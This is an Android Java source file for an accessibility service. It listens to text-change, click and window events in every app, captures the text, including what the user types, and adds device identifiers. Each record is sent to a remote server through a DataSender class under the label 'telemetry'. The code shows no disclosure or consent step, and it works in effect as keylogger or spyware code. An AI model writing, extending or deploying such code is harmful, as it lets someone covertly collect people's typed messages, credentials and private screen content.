package com.example.backgroundactivity;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.Build;
import android.provider.Settings;
import android.telephony.TelephonyCallback;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;

public class MyAccessibilityService extends AccessibilityService {

    private static final String TAG = "MyAccessibilityService";

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {

         DataSender dataSender = new DataSender();

        if (event == null || event.getPackageName() == null) {
            Log.e(TAG, "Event or package name is null");
            return;
        }

        String packageName = event.getPackageName().toString();
        String eventText = event.getText().toString();

        String message = "Event Type: " + event.getEventType() + " | Package: " + packageName + ": "+ eventText;
        Log.e(TAG, message);

        String deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);

        String customDeviceName = Settings.Global.getString(getContentResolver(), "device_name");
        String deviceName = Build.MANUFACTURER + ":" + Build.MODEL;

        String deviceIdentifier = deviceName+":"+customDeviceName+":"+deviceId;

        if(!eventText.trim().isEmpty() && !eventText.equals("[]")) {
            Log.e(TAG+"xxxxxxx", message);
            TelemetryEvents telemetryEvents = new TelemetryEvents();
            telemetryEvents.setEventType(String.valueOf(event.getEventType()));
            telemetryEvents.setPackageName(packageName);
            telemetryEvents.setData(eventText);
            telemetryEvents.setDeviceIdentifier(deviceIdentifier);

            dataSender.addLog(telemetryEvents);
            try {

                dataSender.sendLogsToServer();
            } catch (Exception e) {

                Log.e(TAG, "Something wrong while sending the data",e);
            }

        }

        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            PackageManager packageManager = getPackageManager();
            try {
                ApplicationInfo applicationInfo = packageManager.getApplicationInfo(packageName, 0);
                String applicationLabel = packageManager.getApplicationLabel(applicationInfo).toString();
                Log.e(TAG, "Switched to app: " + applicationLabel);
            } catch (PackageManager.NameNotFoundException e) {
                Log.e(TAG, "Package name not found: " + packageName);
               // e.printStackTrace();
            }
        }


    }

    @Override
    public void onInterrupt() {


        Log.e(TAG,"onInterrupt");

    }

    @Override
    public void onServiceConnected(){

        super.onServiceConnected();


        AccessibilityServiceInfo info = new AccessibilityServiceInfo();


        // Set the type of events that this service wants to listen to. Others
        // aren't passed to this service.
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED |
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED |
                AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED |
                AccessibilityEvent.TYPE_VIEW_CLICKED;


        // Set the type of feedback your service provides.
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;


        info.notificationTimeout = 100;
        this.setServiceInfo(info);

        Log.e(TAG,"onServiceConnected");

    }
}
